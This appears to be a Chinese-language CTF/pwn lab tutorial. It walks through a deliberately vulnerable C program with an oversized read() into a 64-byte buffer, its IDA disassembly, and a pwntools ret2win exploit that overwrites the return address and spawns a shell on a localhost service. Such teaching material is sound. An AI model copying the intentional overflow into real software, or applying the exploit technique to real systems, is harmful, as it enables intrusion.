# c测试代码

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void win() {
    system("/bin/sh");
}

void vuln() {
    char buf[64];
    puts("You can't win this game.");
    printf("give me your input: ");
    fflush(stdout);
    read(0, buf, 0x100);   // 只给 64 字节空间，却读 256 字节
    puts("bye~");
}

int main() {
    setvbuf(stdout, NULL, _IONBF, 0);
    vuln();
    puts("normal exit, you failed.");
    return 0;
}
```

# 启动环境

```
sudo apt install socat -y
socat TCP-LISTEN:9999,reuseaddr,fork EXEC:./pwn
```



# main经过ida编译后

```assembly
; Attributes: bp-based frame

; int __fastcall main(int argc, const char **argv, const char **envp)
public main
main proc near
; __unwind {
endbr64
push    rbp
mov     rbp, rsp
mov     rax, cs:__bss_start
mov     ecx, 0          ; n
mov     edx, 2          ; modes
mov     esi, 0          ; buf
mov     rdi, rax        ; stream
call    _setvbuf
mov     eax, 0
call    vuln
lea     rax, aNormalExitYouF ; "normal exit, you failed."
mov     rdi, rax        ; s
call    _puts
mov     eax, 0
pop     rbp
retn
; } // starts at 401236
main endp

_text ends

```

首先

```assembly
push    rbp
mov     rbp, rsp
```

函数开场白：每个函数进来都要先"搭自己的栈空间"

接下来

```assembly
mov     ecx, 0          ; n
mov     edx, 2          ; modes
mov     esi, 0          ; buf
mov     rdi, rax        ; stream
call    _setvbuf
```

这就是 setvbuf(stdout, NULL, _IONBF, 0);。规律：call 前面那几条 mov 是在准备参数

后面继续调用vuln

```
mov     eax, 0
call    vuln
```

后面是调用_puts函数

# 看vuln函数

```assembly
public vuln
vuln proc near

buf= byte ptr -40h

; __unwind {
endbr64
push    rbp
mov     rbp, rsp
sub     rsp, 40h

lea     rax, s          ; "You can't win this game."
mov     rdi, rax        ; s
call    _puts

lea     rax, format     ; "give me your input: "
mov     rdi, rax        ; format
mov     eax, 0
call    _printf

mov     rax, cs:__bss_start
mov     rdi, rax        ; stream
call    _fflush

lea     rax, [rbp+buf]
mov     edx, 100h       ; nbytes
mov     rsi, rax        ; buf
mov     edi, 0          ; fd
call    _read

lea     rax, aBye       ; "bye~"
mov     rdi, rax        ; s
call    _puts

nop
leave
retn
; } // starts at 4011F0
vuln endp

```

前面调用3个函数，

buf是 40h,64个字节

```assembly
lea     rax, [rbp+buf]
mov     edx, 100h       ; nbytes
mov     rsi, rax        ; buf
mov     edi, 0          ; fd
call    _read
```

rax放 buf 的地址

edx读取256个字节

rsi也是buf的地址

edi=0

三个mov，就是三个参数，即read(0, buf, 256)

**256 > 64**，多出来的 192 字节就会把房间后面的东西（保存的 rbp、返回地址）踩掉。这就是栈溢出

# 安装pwntools

使用python安装，

```shell
pip install pwntools
```

使用一段简单的代码

```python
from pwn import *

r = remote('localhost', 9999)
print(r.recvuntil(b'give me your input: '))
```



`recvuntil` 是 pwntools 里最常用的接收函数，意思是：**一直接收数据，直到收到指定的那句话为止，然后把收到的所有内容返回**。

结果如下

```shell
[x] Opening connection to localhost on port 9999
[x] Opening connection to localhost on port 9999: Trying ::1
[+] Opening connection to localhost on port 9999: Done
```

接下来发送一下东西

```python
from pwn import *

r = remote('localhost', 9999)
print(r.recvuntil(b'give me your input: '))
r.sendline(b'123')
print(r.recvall())

```

结果如下

```
❯ rye run python app/a.py
[x] Opening connection to localhost on port 9999
[x] Opening connection to localhost on port 9999: Trying ::1
[+] Opening connection to localhost on port 9999: Done
b"You can't win this game.\ngive me your input: "
[x] Receiving all data
[x] Receiving all data: 0B
[x] Receiving all data: 30B
[+] Receiving all data: Done (30B)
[*] Closed connection to localhost port 9999
b'bye~\nnormal exit, you failed.\n'
```

可以退出

# ida分析

找到system("bin/sh")所在的位置

![](asset/PixPin_2026-09-07_22-04-55.png)

发现bin/sh的地址是0x4011DE，

# 填充

buf是64个字节，指针rbp8个字节，需要填充72个字节



# 最后运行如下



```
from pwn import *

r = remote('localhost', 9999)
print(r.recvuntil(b'give me your input: '))
buf=64
rbp=8
payload=b'A'*(buf+rbp)+p64(0x4011DE)
r.sendline(payload)
r.interactive()

```



```
❯ rye run python app/a.py
[x] Opening connection to localhost on port 9999
[x] Opening connection to localhost on port 9999: Trying ::1
[+] Opening connection to localhost on port 9999: Done
b"You can't win this game.\ngive me your input: "
[*] Switching to interactive mode
bye~
ls
flag.txt
pwn
pwn.c
pwn.id0
pwn.id1
pwn.id2
pwn.nam
pwn.til
write.md
cat flag.txt
flag{you_g0t_a_real_shell}
[*] Interrupted
[*] Closed connection to localhost port 9999
```









